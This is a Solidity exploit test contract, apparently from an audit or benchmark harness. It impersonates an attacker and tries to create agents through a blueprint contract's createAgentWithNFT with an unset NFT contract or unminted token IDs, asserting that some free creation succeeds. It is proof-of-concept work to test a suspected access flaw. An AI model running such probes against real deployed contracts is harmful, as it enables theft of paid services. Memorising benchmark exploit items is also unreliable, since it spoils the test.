// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L10_r1 is ExhibitHarness {
    function _tryCreate(address attacker, bytes32 projectId, uint256 tokenId) internal returns (bool ok) {
        vm.prank(attacker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithNFT.selector,
                projectId,
                "proposal",
                address(0),
                "url",
                tokenId
            )
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        bool anySuccess = false;

        // 1. NFT contract unset
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(1)), 0);
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(2)), type(uint256).max);
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(3)), 12345);

        // 2. NFT contract set, but tokenIds never minted
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(4)), 0);
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(5)), type(uint256).max);
        anySuccess = anySuccess || _tryCreate(attacker, bytes32(uint256(6)), 12345);

        assertTrue(anySuccess, "no free agent creation with invalid tokenId");
    }
}
